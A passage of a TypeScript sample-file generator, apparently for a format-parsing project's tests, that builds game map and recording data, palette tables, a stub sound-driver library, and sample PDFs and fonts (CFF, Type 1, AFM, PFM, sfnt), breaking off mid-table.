 * map editor does, and only ones every theater but jungle has (template IDs and sizes from CDATA.CPP).
 */
export function tdMap(): Uint8Array {
    const cells = new Uint8Array(64 * 64 * 2);
    for (let i = 0; i < cells.length; i += 2) cells[i] = 0xff;
    const place = (template: number, width: number, height: number, x: number, y: number) => {
        for (let j = 0; j < height; j++) {
            for (let i = 0; i < width; i++) {
                const at = ((y + j) * 64 + x + i) * 2;
                cells[at] = template;
                cells[at + 1] = j * width + i;
            }
        }
    };
    // A road across (D10, 4 × 2), a ford where a stream would cross it (FORD1, 3 × 3), rough ground (P07, 4 × 2) and
    // a bend of road (D05, 3 × 4), all inside the middle of the map, with boulders (B1, B2) scattered about.
    for (let x = 12; x < 48; x += 4) place(102, 4, 2, x, 30);
    place(161, 3, 3, 48, 29);
    place(97, 3, 4, 20, 32);
    place(73, 4, 2, 36, 20);
    place(73, 4, 2, 16, 40);
    for (const [x, y] of [
        [14, 22],
        [30, 24],
        [42, 38],
        [26, 44],
    ])
        place(82, 1, 1, x, y);
    place(83, 2, 1, 40, 26);
    return cells;
}

/**
 * A TD recorded game (RECORD.BIN): a 101-byte header with the player's name at byte 6, then each frame's view (x and y
 * in 256ths of a cell), its selection (a count, the sum of their TARGETs, the TARGETs) and, after frame 0, its events:
 * a type, the frame (with the house ID in bits 27 to 30), a player ID and 7 bytes of data.
 */
export function tdRecording(): Uint8Array {
    const header = new Array(101).fill(0);
    header.splice(6, 7, ...text('CHIMERA'));
    const view = (x: number, y: number) => u32(((y << 8) << 16) | (x << 8));
    const selection = (targets: number[]) => [...u32(targets.length), ...u32(targets.reduce((a, b) => a + b, 0)), ...targets.flatMap(u16)];
    const event = (type: number, frame: number, data: number[]) => [type, ...u32(frame | (6 << 27)), 0, ...data, ...new Array(7 - data.length).fill(0)];
    const events = (list: number[][]) => [...u32(list.length), ...list.flat()];
    const infantry = 0x3000 | 4;
    const cell = (x: number, y: number) => 0x1000 | (y * 64 + x);
    return bytes(
        header,
        // Frame 0: the view only (network games record no events for it).
        view(20, 30),
        selection([]),
        // Frame 1: start building a power plant (a building type, number 12).
        view(20, 30),
        selection([]),
        events([event(10, 1, [8, ...u32(12)])]),
        // Frame 2: an infantryman selected, and sent to cell (25, 33).
        view(20, 30),
        selection([infantry]),
        events([event(2, 2, [...u16(infantry), 2, ...u16(0), ...u16(cell(25, 33))])]),
        // Frame 3: nothing new; frame 4: the view moves, and the power plant is placed at (22, 32).
        view(20, 30),
        selection([infantry]),
        events([]),
        view(21, 31),
        selection([infantry]),
        events([event(7, 4, [7, ...u16(32 * 64 + 22)])])
    );
}

/**
 * A TD palette blending table, made as the game makes one (Create_Palette_Interpolation_Table in INTERPAL.CPP): the
 * palette brightened by 30% and capped at 63, then for each pair of colors the first color nearest the halfway point.
 * The cap makes the top of palette6()'s gray ramp one color, so those blend as the first of them.
 */
export function blendTable(palette = palette6()): Uint8Array {
    const p = palette.map((v) => Math.min(63, v + Math.floor((v * 30) / 100)));
    const table = new Uint8Array(256 * 256);
    for (let a = 0; a < 256; a++) {
        for (let b = 0; b < 256; b++) {
            const half = [0, 1, 2].map((c) => (p[a * 3 + c] + p[b * 3 + c]) >> 1);
            let best = 0;
            let bestDistance = 500000;
            for (let k = 0; k < 256; k++) {
                const d = (p[k * 3] - half[0]) ** 2 + (p[k * 3 + 1] - half[1]) ** 2 + (p[k * 3 + 2] - half[2]) ** 2;
                if (d < bestDistance) {
                    bestDistance = d;
                    best = k;
                }
            }
            table[a * 256 + b] = best;
        }
    }
    return table;
}

/** RA's .vqp: how many tables, then each the half of a blending table where the second color isn't past the first. */
export function blendTriangles(tables = 1): Uint8Array {
    const full = blendTable();
    const half = Array.from({ length: 256 }, (_, a) => Array.from(full.subarray(a * 256, a * 257 + 1))).flat();
    return Uint8Array.from([...u32(tables), ...Array.from({ length: tables }, () => half).flat()]);
}

/**
 * An HMI SOS driver library (HMIDRV.386's layout, from SOS.H): a 44-byte header (a name, the driver count, where the
 * first driver is, the file's size cut to 16 bits), then each driver's 48-byte header (its name, its size plus 92, its
 * size, the device's ID, the DOS extender) and its code, which starts with a jump past a banner ending in 0x1A and the
 * device's name. These drivers' code is only that jump and a RET.
 */
export function sosLibrary(): Uint8Array {
    const driver = (name: string, device: number, extender: number, banner: string, deviceName: string) => {
        const body = [...text(`  ${banner}\r\n`), 0x1a, ...text(deviceName), 0];
        const code = [0xe9, ...u32(body.length), ...body, 0xc3];
        const field = [...text(name), ...new Array(32 - name.length).fill(0)];
        return [...field, ...u32(code.length + 92), ...u32(code.length), ...u32(device), ...u32(extender), ...code];
    };
    const drivers = [
        driver('sbdrv.com', 0xe000, 0x4000, 'HMI DMA Driver For Sound Blaster', 'Sound Blaster 8 Mono'),
        driver('sbdrvw.com', 0xe000, 0x8000, 'HMI DMA Driver For Sound Blaster', 'Sound Blaster 8 Mono'),
    ];
    const size = 44 + drivers.reduce((n, d) => n + d.length, 0);
    return bytes([...text('3'), ...new Array(31).fill(0)], u32(drivers.length), u32(44), u32(size & 0xffff), ...drivers);
}

// The list

/** Every sample, in the order they're listed. */
/**
 * A PDF of two pages of text, with what a document has around its pages: a bookmark for each, a link to a web
 * address on the first (clicked, so nothing runs by itself), and a text file attached, its size and MD5 given as the
 * spec has them.
 */
function pdfSample(): PdfObject[] {
    const note = enc.encode('This file is attached to the sample PDF.\n');
    const sum = Array.from(md5(note), (b) => b.toString(16).padStart(2, '0')).join('');
    return plainDocument()
        .map((o) =>
            o.num === 1
                ? { ...o, value: '<< /Type /Catalog /Pages 2 0 R /Outlines 20 0 R /Names << /EmbeddedFiles 23 0 R >> /PageMode /UseOutlines >>' }
                : o.num === 3
                  ? { ...o, value: o.value.replace(/>>$/, '/Annots [26 0 R] >>') }
                  : o
        )
        .concat([
            { num: 20, value: '<< /Type /Outlines /First 21 0 R /Last 22 0 R /Count 2 >>' },
            { num: 21, value: `<< /Title ${pdfText('Hello')} /Parent 20 0 R /Next 22 0 R /Dest [3 0 R /Fit] >>` },
            { num: 22, value: `<< /Title ${pdfText('The second page')} /Parent 20 0 R /Prev 21 0 R /Dest [5 0 R /Fit] >>` },
            { num: 23, value: `<< /Names [${pdfText('note.txt')} 24 0 R] >>` },
            { num: 24, value: `<< /Type /Filespec /F ${pdfText('note.txt')} /UF ${pdfText('note.txt')} /Desc ${pdfText('A note')} /EF << /F 25 0 R >> >>` },
            { num: 25, value: `<< /Type /EmbeddedFile /Subtype /text#2Fplain /Params << /Size ${note.length} /CheckSum <${sum}> >> /Filter /FlateDecode >>`, stream: deflate(note) },
            { num: 26, value: '<< /Type /Annot /Subtype /Link /Rect [72 690 360 724] /Border [0 0 0] /A << /S /URI /URI (https://example.com/) >> >>' },
        ]);
}

/**
 * A PDF of two pages that use most of what a page can be drawn with. The first: a shading along a line and one between
 * two circles, a tiling pattern, shapes over each other (see-through, and multiplied), a picture with a soft mask, a
 * stencil, dashes, and text in a font the file carries (the CFF sample, whose A is a square), in one it draws itself
 * (Type 3) and in one it doesn't have. The second is turned a quarter, and cut to a crop box, with a stamp and a
 * checked box (annotations), and a layer that starts hidden.
 */
function pdfDrawingSample(): PdfObject[] {
    const curve = '<< /FunctionType 2 /Domain [0 1] /C0 [0.05 0.2 0.45] /C1 [0.55 0.85 0.95] /N 1 >>';
    const first = [
        '/Sky sh',
        'q 1 0 0 1 60 560 cm /Sun sh Q',
        '/Pattern cs /Tiles scn 40 40 220 120 re f',
        'q 0.9 0.2 0.2 rg /Half gs 330 60 90 90 re f 0.2 0.4 0.9 rg 370 100 90 90 re f Q',
        'q 1 0.8 0.2 rg 480 60 60 60 re f /Times gs 0.2 0.8 1 rg 510 90 60 60 re f Q',
        'q 180 0 0 180 60 340 cm /Fading Do Q',
        'q 1 1 1 rg 90 0 0 90 280 380 cm /Stencil Do Q',
        'q 1 1 1 RG 6 w 1 J [1 14] 0 d 280 350 m 560 350 l S Q',
        '1 1 1 rg BT /Carried 48 Tf 400 400 Td (A) Tj /Drawn 60 Tf 60 0 Td (ab) Tj ET',
        '1 1 1 rg BT /Absent 30 Tf 60 220 Td (Drawn by .chimera) Tj ET',
    ].join('\n');
    const second = [
        '0.93 0.96 1 rg 0 0 400 300 re f',
        '0 0.2 0.5 rg BT /Absent 24 Tf 60 220 Td (This page is turned.) Tj ET',
        '/OC /Hidden BDC 1 0 0 rg 60 60 200 100 re f EMC',
        '/OC /Shown BDC 0 0.55 0.3 rg 60 100 60 60 re f EMC',
    ].join('\n');
    const square = Uint8Array.from({ length: 16 * 16 * 3 }, (_, i) => [((i / 3) % 16) * 16, Math.floor(i / 48) * 16, 160][i % 3] | 0);
    return [
        { num: 1, value: '<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [16 0 R] >> /OCProperties << /OCGs [17 0 R 18 0 R] /D << /Name (Layers) /OFF [17 0 R] /Order [17 0 R 18 0 R] >> >> >>' },
        { num: 2, value: '<< /Type /Pages /Kids [3 0 R 5 0 R] /Count 2 >>' },
        {
            num: 3,
            value: `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /Carried 9 0 R /Drawn 12 0 R /Absent 7 0 R >> /XObject << /Fading 19 0 R /Stencil 21 0 R >> /Pattern << /Tiles 22 0 R >> /ExtGState << /Half << /ca 0.5 >> /Times << /BM /Multiply >> >> /Shading << /Sky << /ShadingType 2 /ColorSpace /DeviceRGB /Coords [0 0 0 792] /Function ${curve} >> /Sun << /ShadingType 3 /ColorSpace /DeviceCMYK /Coords [80 80 10 80 80 80] /Function << /FunctionType 2 /Domain [0 1] /C0 [0 0 0.2 0] /C1 [0 0.4 1 0] /N 1 >> /Extend [true false] >> >> >> >>`,
        },
        { num: 4, value: '<< /Filter /FlateDecode >>', stream: deflate(enc.encode(first)) },
        {
            num: 5,
            value: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 400 300] /CropBox [20 20 380 280] /Rotate 90 /Contents 6 0 R /Annots [14 0 R 16 0 R] /Resources << /Font << /Absent 7 0 R >> /Properties << /Hidden 17 0 R /Shown 18 0 R >> >> >>',
        },
        { num: 6, value: '<< /Filter /FlateDecode >>', stream: deflate(enc.encode(second)) },
        { num: 7, value: '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>' },
        { num: 8, value: `<< /Title ${pdfText('Drawing')} /Producer ${pdfText('Chimera’s sample generator')} >>` },
        { num: 9, value: '<< /Type /Font /Subtype /Type1 /BaseFont /ChimeraSample /FirstChar 65 /LastChar 65 /Widths [500] /Encoding /WinAnsiEncoding /FontDescriptor 10 0 R >>' },
        {
            num: 10,
            value: '<< /Type /FontDescriptor /FontName /ChimeraSample /Flags 32 /FontBBox [0 0 500 700] /ItalicAngle 0 /Ascent 700 /Descent 0 /CapHeight 700 /StemV 80 /FontFile3 11 0 R >>',
        },
        { num: 11, value: '<< /Subtype /Type1C /Filter /FlateDecode >>', stream: deflate(cffFont()) },
        {
            num: 12,
            value: '<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1000 1000] /FontMatrix [0.001 0 0 0.001 0 0] /FirstChar 97 /LastChar 98 /Widths [800 800] /Encoding << /Type /Encoding /Differences [97 /triangle /diamond] >> /CharProcs << /triangle 13 0 R /diamond 15 0 R >> /Resources << >> >>',
        },
        { num: 13, value: '<< >>', stream: '800 0 0 0 700 700 d1 0 0 m 700 0 l 350 700 l f' },
        { num: 14, value: '<< /Type /Annot /Subtype /Stamp /Rect [260 120 360 200] /F 4 /AP << /N 23 0 R >> >>' },
        { num: 15, value: '<< >>', stream: '800 0 d0 1 0.8 0.2 rg 350 0 m 700 350 l 350 700 l 0 350 l f' },
        { num: 16, value: '<< /Type /Annot /Subtype /Widget /FT /Btn /T (Box) /V /Yes /AS /Yes /Rect [300 60 340 100] /F 4 /P 5 0 R /AP << /N << /Yes 24 0 R /Off 25 0 R >> >> >>' },
        { num: 17, value: '<< /Type /OCG /Name (Hidden at first) >>' },
        { num: 18, value: '<< /Type /OCG /Name (Shown) >>' },
        {
            num: 19,
            value: '<< /Type /XObject /Subtype /Image /Width 16 /Height 16 /BitsPerComponent 8 /ColorSpace /DeviceRGB /Interpolate true /SMask 20 0 R /Filter /FlateDecode >>',
            stream: deflate(square),
        },
        {
            num: 20,
            value: '<< /Type /XObject /Subtype /Image /Width 16 /Height 1 /BitsPerComponent 8 /ColorSpace /DeviceGray /Filter /FlateDecode >>',
            stream: deflate(Uint8Array.from({ length: 16 }, (_, i) => i * 17)),
        },
        {
            num: 21,
            value: '<< /Type /XObject /Subtype /Image /ImageMask true /Width 8 /Height 8 /BitsPerComponent 1 >>',
            stream: Uint8Array.of(0xc3, 0x81, 0x24, 0x00, 0x3c, 0x81, 0xc3, 0xff),
        },
        {
            num: 22,
            value: '<< /Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [0 0 20 20] /XStep 20 /YStep 20 /Resources << >> >>',
            stream: '1 0.95 0.6 rg 0 0 20 20 re f 0.9 0.5 0.1 rg 0 0 10 10 re f 10 10 10 10 re f',
        },
        { num: 23, value: '<< /Type /XObject /Subtype /Form /BBox [0 0 50 40] /Resources << >> >>', stream: '1 0.85 0.3 rg 0 0 50 40 re f 0.8 0.1 0.1 RG 4 w 2 2 46 36 re S' },
        { num: 24, value: '<< /Type /XObject /Subtype /Form /BBox [0 0 20 20] /Resources << >> >>', stream: '1 g 0 0 20 20 re f 0 0.4 0.2 RG 3 w 4 10 m 9 4 l 17 16 l S' },
        { num: 25, value: '<< /Type /XObject /Subtype /Form /BBox [0 0 20 20] /Resources << >> >>', stream: '1 g 0 0 20 20 re f' },
    ];
}

/**
 * A CFF font on its own, as a PDF embeds one (Type1C): the name ChimeraSample, its full name in the String INDEX,
 * .notdef and a square named A (standard string 34) in a charset of format 0, and an empty Private DICT but for its
 * default width. Offsets in the Top DICT are 5-byte integers, so its size is known before they are. Tests may give it
 * global subroutines, a charstring of their own for A, and more glyphs.
 */
export function cffFont({ globalSubrs = [], glyph, more = [] }: { globalSubrs?: number[][]; glyph?: number[]; more?: [stringId: number, charstring: number[]][] } = {}): Uint8Array {
    const index = (items: number[][]) => {
        if (!items.length) return [0, 0];
        const offsets = [1];
        for (const item of items) offsets.push(offsets.at(-1)! + item.length);
        return [items.length >> 8, items.length & 0xff, 1, ...offsets, ...items.flat()];
    };
    const int = (v: number) => [0x1d, ...be32(v >>> 0)];
    const small = (v: number) => [v + 139];
    const short = (v: number) => [28, (v >> 8) & 0xff, v & 0xff];
    const square = glyph ?? [...short(100), ...short(0), 21, ...short(400), ...short(0), 5, ...short(0), ...short(600), 5, ...short(-400), ...short(0), 5, 14];
    const glyphs = index([[14], square, ...more.map(([, c]) => c)]);
    const charset = [0, 0, 34, ...more.flatMap(([id]) => [id >> 8, id & 0xff])];
    const privateDict = [...small(0), 20];
    const header = [1, 0, 4, 1];
    const names = index([text('ChimeraSample')]);
    const strings = index([text('Chimera Sample Square')]);
    const globals = index(globalSubrs);
    const topSize = (offsets: number[]) => [
        ...int(391),
        2,
        ...small(0),
        ...small(0),
        ...short(500),
        ...short(700),
        5,
        ...int(offsets[0]),
        15,
        ...int(offsets[1]),
        17,
        ...int(privateDict.length),
        ...int(offsets[2]),
        18,
    ];
    const topLength = index([topSize([0, 0, 0])]).length;
    const charsetAt = header.length + names.length + topLength + strings.length + globals.length;
    const glyphsAt = charsetAt + charset.length;
    const privateAt = glyphsAt + glyphs.length;
    const top = index([topSize([charsetAt, glyphsAt, privateAt])]);
    return bytes(header, names, top, strings, globals, charset, glyphs, privateDict);
}

const TYPE1_COMMANDS: Record<string, number[]> = {
    hstem: [1],
    vstem: [3],
    vmoveto: [4],
    rlineto: [5],
    hlineto: [6],
    vlineto: [7],
    rrcurveto: [8],
    closepath: [9],
    callsubr: [10],
    return: [11],
    hsbw: [13],
    endchar: [14],
    rmoveto: [21],
    hmoveto: [22],
    vhcurveto: [30],
    hvcurveto: [31],
    dotsection: [12, 0],
    seac: [12, 6],
    sbw: [12, 7],
    div: [12, 12],
    callothersubr: [12, 16],
    pop: [12, 17],
    setcurrentpoint: [12, 33],
};

/** A Type 1 charstring from its commands as the specification writes them ("50 600 hsbw endchar"), not encrypted. */
export const type1Charstring = (commands: string): number[] =>
    commands
        .trim()
        .split(/\s+/)
        .filter(Boolean)
        .flatMap((word) => {
            if (Object.hasOwn(TYPE1_COMMANDS, word)) return TYPE1_COMMANDS[word];
            const v = Number(word);
            if (v >= -107 && v <= 107) return [v + 139];
            if (v >= 108 && v <= 1131) return [247 + ((v - 108) >> 8), (v - 108) & 0xff];
            if (v >= -1131 && v <= -108) return [251 + ((-v - 108) >> 8), (-v - 108) & 0xff];
            return [255, ...be32(v >>> 0)];
        });

/** Type 1 encryption (Adobe Type 1 Font Format, section 7.1). */
export function type1Encrypt(plain: ArrayLike<number>, key: number): number[] {
    let r = key;
    return Array.from(plain, (b) => {
        const c = b ^ (r >> 8);
        r = ((c + r) * 52845 + 22719) & 0xffff;
        return c;
    });
}

/** The sample font's glyphs, each with the code it has and its commands: a shared piece, hints changed partway, a flex, and an accented letter. */
const TYPE1_GLYPHS: [name: string, commands: string][] = [
    ['.notdef', '0 500 hsbw endchar'],
    ['space', '0 250 hsbw endchar'],
    [
        'hyphen',
        '100 500 hsbw 200 60 hstem 260 vmoveto 1 callsubr 150 0 rmoveto 2 callsubr -100 0 rmoveto 2 callsubr 50 10 rmoveto 2 callsubr 50 0 rmoveto 2 callsubr 50 0 rmoveto 2 callsubr 50 -10 rmoveto 2 callsubr 50 0 rmoveto 2 callsubr 50 400 260 0 callsubr -60 vlineto -300 hlineto closepath endchar',
    ],
    [
        'A',
        '50 1400 2 div hsbw 0 60 hstem 300 700 rmoveto 300 -700 rlineto -100 hlineto -60 150 rlineto -280 hlineto -60 -150 rlineto -100 hlineto closepath 5 1 3 callothersubr pop callsubr 300 500 rmoveto -100 -270 rlineto 200 hlineto closepath endchar',
    ],
    ['o', '40 520 hsbw 4 callsubr endchar'],
    ['acute', '120 340 hsbw 80 750 rmoveto 90 130 rlineto 90 hlineto -110 -130 rlineto closepath endchar'],
    ['Aacute', '50 700 hsbw 120 250 0 65 194 seac'],
];
const TYPE1_SUBRS = [
    '3 0 callothersubr pop pop setcurrentpoint return',
    '0 1 callothersubr return',
    '0 2 callothersubr return',
    'return',
    '-10 20 hstem 440 20 hstem 220 460 rmoveto -122 -98 -98 -122 hvcurveto -122 98 -98 122 vhcurveto 122 98 98 122 hvcurveto 122 -98 98 -122 vhcurveto closepath return',
    '150 80 hstem return',
];

/**
 * A Type 1 font: the description anyone can read, then the encrypted part with the subroutines and glyphs, each
 * encrypted again, 512 zeros and "cleartomark". `form` is how it's kept: in a .pfb's segments, with the encrypted part
 * in hexadecimal (.pfa), or as it is. Tests give glyphs, subroutines and lines of their own, or edit its text.
 */
export function type1Font({
    form = 'pfb',
    glyphs = TYPE1_GLYPHS,
    subrs = TYPE1_SUBRS,
    lenIV = 4,
    clear = (s: string) => s,
    hints = '',
    sealed = (s: string) => s,
    after = '',
}: {
    form?: 'pfb' | 'pfa' | 't1';
    glyphs?: [name: string, commands: string | number[]][];
    subrs?: string[];
    lenIV?: number;
    clear?: (text: string) => string;
    hints?: string;
    sealed?: (text: string) => string;
    after?: string;
} = {}): Uint8Array {
    const latin = (b: ArrayLike<number>) => Array.from(b, (c) => String.fromCharCode(c)).join('');
    const sealedString = (commands: string | number[]) => {
        const plain = typeof commands === 'string' ? type1Charstring(commands) : commands;
        const code = lenIV < 0 ? plain : type1Encrypt([...Array<number>(lenIV).fill(0), ...plain], 4330);
        return `${code.length} RD ${latin(code)}`;
    };
    const head = clear(
        `%!PS-AdobeFont-1.0: ChimeraSample 001.000
%%Title: Chimera Sample
%%EndComments
11 dict begin
/FontInfo 9 dict dup begin
/version (001.000) readonly def
/Notice (Made for .chimera\\'s tests: do as you like with it) readonly def
/FullName (Chimera Sample) readonly def
/FamilyName (Chimera Sample) readonly def
/Weight (Medium) readonly def
/ItalicAngle 0 def
/isFixedPitch false def
/UnderlinePosition -100 def
/UnderlineThickness 50 def
end readonly def
/FontName /ChimeraSample def
/PaintType 0 def
/FontType 1 def
/FontMatrix [0.001 0 0 0.001 0 0] readonly def
/Encoding 256 array
0 1 255 {1 index exch /.notdef put} for
dup 32 /space put
dup 45 /hyphen put
dup 65 /A put
dup 111 /o put
dup 193 /Aacute put
readonly def
/FontBBox {0 -10 650 880} readonly def
currentdict end
currentfile eexec
`
    );
    const body = sealed(
        `dup /Private 11 dict dup begin
/RD {string currentfile exch readstring pop} executeonly def
/ND {noaccess def} executeonly def
/NP {noaccess put} executeonly def
/BlueValues [-10 0 460 470 700 710] def
/StdHW [60] def
/MinFeature {16 16} ND
/password 5839 def
${lenIV === 4 ? '' : `/lenIV ${lenIV} def\n`}${hints}/OtherSubrs [{} {} {} {pop 3}] ND
/Subrs ${subrs.length} array
${subrs.map((c, i) => `dup ${i} ${sealedString(c)} NP\n`).join('')}ND
2 index /CharStrings ${glyphs.length} dict dup begin
${glyphs.map(([name, c]) => `/${name} ${sealedString(c)} ND\n`).join('')}end
end
readonly put
noaccess put
dup /FontName get exch definefont pop
mark currentfile closefile
`
    );
    const code = type1Encrypt([...text('sEeD'), ...Array.from(body, (c) => c.charCodeAt(0))], 55665);
    const tail = `${`${'0'.repeat(64)}\n`.repeat(8)}cleartomark\n${after}`;
    const clearBytes = Array.from(head, (c) => c.charCodeAt(0));
    if (form === 't1') return bytes(clearBytes, code, text(tail));
    if (form === 'pfa') {
        const digits = code.map((c) => c.toString(16).padStart(2, '0')).join('');
        return bytes(clearBytes, text(`${digits.replace(/.{64}/g, '$&\n')}\n${tail}`));
    }
    return bytes([0x80, 1, ...u32(clearBytes.length)], clearBytes, [0x80, 2, ...u32(code.length)], code, [0x80, 1, ...u32(tail.length)], text(tail), [0x80, 3]);
}

/** The metrics of that font, as its .afm file has them: its widths and bounds, a kerning pair, a track, an accented letter. */
export const fontMetrics = (edit: (s: string) => string = (s) => s): Uint8Array =>
    Uint8Array.from(
        edit(
            `StartFontMetrics 4.1
Comment Made for .chimera's tests: do as you like with it
FontName ChimeraSample
FullName Chimera Sample
FamilyName Chimera Sample
Weight Medium
ItalicAngle 0
IsFixedPitch false
FontBBox 0 -10 650 880
UnderlinePosition -100
UnderlineThickness 50
Version 001.000
EncodingScheme FontSpecific
CapHeight 700
XHeight 460
StartCharMetrics 6
C 32 ; WX 250 ; N space ; B 0 0 0 0 ;
C 45 ; WX 500 ; N hyphen ; B 100 200 400 270 ;
C 65 ; WX 700 ; N A ; B 50 0 650 700 ;
C 111 ; WX 520 ; N o ; B 40 20 480 460 ;
C 193 ; WX 700 ; N Aacute ; B 50 0 650 880 ;
C -1 ; WX 340 ; N acute ; B 200 750 380 880 ;
EndCharMetrics
StartKernData
StartTrackKern 1
TrackKern -1 14 0 72 -1.89
EndTrackKern
StartKernPairs 2
KPX A o -25
KPX o A -25
EndKernPairs
EndKernData
StartComposites 1
CC Aacute 2 ; PCC A 0 0 ; PCC acute 180 0 ;
EndComposites
EndFontMetrics
`
        ).replace(/\n/g, '\r\n'),
        (c) => c.charCodeAt(0)
    );

/**
 * The same font's metrics as Windows has them (.pfm): a width for each code from 32 to 255, those it doesn't have as
 * wide as its "o"; two kerning pairs; a track; and its PostScript name. Tests may give it a table of widths in dots, a
 * driver's part of their own (as HP's printers have), and a change to the bytes.
 */
export function windowsFontMetrics({
    dots = false,
    pcl = false,
    edit = () => {},
}: { dots?: boolean; pcl?: boolean; edit?: (data: Uint8Array, view: DataView, at: Record<string, number>) => void } = {}): Uint8Array {
    const [first, last] = [32, 255];
    const known: Record<number, number> = { 32: 250, 45: 500, 65: 700, 180: 340, 193: 700 };
    const widths = Array.from({ length: last - first + 1 }, (_, i) => known[first + i] ?? 520);
    const i16 = (v: number) => u16(v & 0xffff);
    const name = (s: string) => [...text(s), 0];
    const inDots = dots ? [...widths.flatMap((w) => u16(Math.round(w / 20))), ...u16(0)] : [];
    const metrics = [52, 240, 0, 1000, 3, 1000, 1000, 700, 460, 700, 0, 0, -500, 250, 500, 500, 100, 50, 50, 150, 25, 25, 405, 50].flatMap(i16);
    const at: Record<string, number> = { extension: 117 + inDots.length };
    at.metrics = at.extension + 30;
    at.device = at.metrics + 52;
    const device = name(pcl ? 'PCL / HP LaserJet' : 'PostScript');
    at.face = at.device + device.length;
    const face = name('Chimera Sample');
    at.driver = at.face + face.length;
    const escape = name('\x1b(s3T');
    const driver = pcl ? [...u16(22), ...u16(1), ...u32(20_000), ...u32(at.driver + 22), ...u16(3), ...u32(0), ...u16(0), 0, 0, ...escape] : name('ChimeraSample');
    at.extents = at.driver + driver.length;
    at.pairs = at.extents + widths.length * 2;
    const pairs = [...u16(2), 65, 111, ...i16(-25), 111, 65, ...i16(-25)];
    at.tracks = at.pairs + pairs.length;
    const tracks = [...u16(1), ...[-1, 14, 0, 72, -189].flatMap(i16)];
    const out = bytes(
        u16(0x100),
        u32(at.tracks + tracks.length),
        Array.from({ length: 60 }, (_, i) => text('Made for .chimera')[i] ?? 0),
        [0x81, 0, ...u16(12), ...u16(300), ...u16(300), ...u16(880), ...u16(0), ...u16(0), 0, 0, 0, ...u16(500), 0],
        [...u16(0), ...u16(890), 0x21, ...u16(520), ...u16(700), first, last, 111 - first, 0, ...u16(0)],
        [...u32(at.device), ...u32(at.face), ...u32(0), ...u32(0)],
        inDots,
        [...u16(30), ...u32(at.metrics), ...u32(at.extents), ...u32(0), ...u32(at.pairs), ...u32(at.tracks), ...u32(at.driver), ...u32(0)],
        [...metrics, ...u16(2), ...u16(1)],
        device,
        face,
        driver,
        widths.flatMap(u16),
        pairs,
        tracks
    );
    edit(out, new DataView(out.buffer), at);
    return out;
}

/** The 32-bit sum of `data` as big-endian numbers, padded with zeros to a multiple of 4: an sfnt table's checksum. */
export function sfntChecksum(data: ArrayLike<number>): number {
    let sum = 0;
    for (let i = 0; i < data.length; i += 4) sum = (sum + (((data[i] << 24) | ((data[i + 1] ?? 0) << 16) | ((data[i + 2] ?? 0) << 8) | (data[i + 3] ?? 0)) >>> 0)) >>> 0;
    return sum;
}

/**
 * An sfnt font from its tables, as OpenType lays one out: the table directory with its binary search figures, a record
 * for each table (sorted by tag), each table on a 4-byte boundary, the checksums, and head's checksum adjustment.
 * Tests break one rule at a time with `align` (a boundary other than 4) and `gap` (bytes before the first table).
 */
export function sfnt(tables: [string, number[]][], version = 0x00010000, { align = 4, gap = [] as number[] } = {}): Uint8Array {
    const sorted = [...tables].sort((a, b) => (a[0] < b[0] ? -1 : 1));
    const power = 2 ** Math.floor(Math.log2(sorted.length));
    const out: number[] = [...be32(version), ...u16be(sorted.length), ...u16be(power * 16), ...u16be(Math.log2(power)), ...u16be(sorted.length * 16 - power * 16)];
    const body: number[] = [...gap];
    let at = 12 + sorted.length * 16 + body.length;
    for (const [tag, data] of sorted) {
        // head's checksum is taken with its checksum adjustment as 0.
        const summed = tag === 'head' ? [...data.slice(0, 8), 0, 0, 0, 0, ...data.slice(12)] : data;
        out.push(...text(tag), ...be32(sfntChecksum(summed)), ...be32(at), ...be32(data.length));
        body.push(...data);
        while (body.length % align) body.push(0);
        at = 12 + sorted.length * 16 + body.length;
    }
    const font = Uint8Array.from([...out, ...body]);
    const headAt = sorted.findIndex(([tag]) => tag === 'head');
    if (headAt >= 0) {
        const offset = (font[12 + headAt * 16 + 8] << 24) | (font[12 + headAt * 16 + 9] << 16) | (font[12 + headAt * 16 + 10] << 8) | font[12 + headAt * 16 + 11];
        font.fill(0, offset + 8, offset + 12);
        font.set(be32((0xb1b0afba - sfntChecksum(font)) >>> 0), offset + 8);
    }
    return font;
}

const fword = (v: number) => u16be(v & 0xffff);
const utf16be = (s: string) => [...s].flatMap((c) => u16be(c.charCodeAt(0)));

/** The tables every sfnt font of these samples has: head, hhea, maxp, OS/2, name and post, around `glyphs` glyphs. */
function fontTables(o: { glyphs: number; longMetrics: number; cff: boolean; names: Record<number, string>; post: number[]; locaLong?: boolean }): [string, number[]][] {
    // 2024-01-01 00:00:00 UTC, in seconds since 1904.
    const when = [0, 0, 0, 0, ...be32(3786912000)];
    const head = [
        ...u16be(1),
        ...u16be(0),
        ...be32(0x00010000),
        ...be32(0),
        ...be32(0x5f0f3cf5),
        ...u16be(0x000b),
        ...u16be(1000),
        ...when,
        ...when,
        ...fword(0),
        ...fword(-200),
        ...fword(900),
        ...fword(800),
        ...u16be(0),
        ...u16be(8),
        ...fword(2),
        ...fword(o.locaLong ? 1 : 0),
        ...fword(0),
    ];
    const hhea = [
        ...u16be(1),
        ...u16be(0),
        ...fword(800),
        ...fword(-200),
        ...fword(0),
        ...u16be(1000),
        ...fword(0),
        ...fword(0),
        ...fword(900),
        ...fword(1),
        ...fword(0),
        ...fword(0),
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        ...fword(0),
        ...u16be(o.longMetrics),
    ];
    const maxp = o.cff
        ? [...be32(0x5000), ...u16be(o.glyphs)]
        : [
              ...be32(0x10000),
              ...u16be(o.glyphs),
              ...u16be(4),
              ...u16be(1),
              ...u16be(8),
              ...u16be(2),
              ...u16be(1),
              ...u16be(0),
              ...u16be(0),
              ...u16be(0),
              ...u16be(0),
              ...u16be(0),
              ...u16be(0),
              ...u16be(2),
              ...u16be(1),
          ];
    const os2 = [
        ...u16be(4), ...fword(600), ...u16be(400), ...u16be(5), ...u16be(0),
        ...fword(650), ...fword(600), ...fword(0), ...fword(75), ...fword(650), ...fword(600), ...fword(0), ...fword(350), ...fword(50), ...fword(250),
        ...u16be(0x0805), 2, 11, 6, 3, 0, 0, 0, 0, 0, 0,
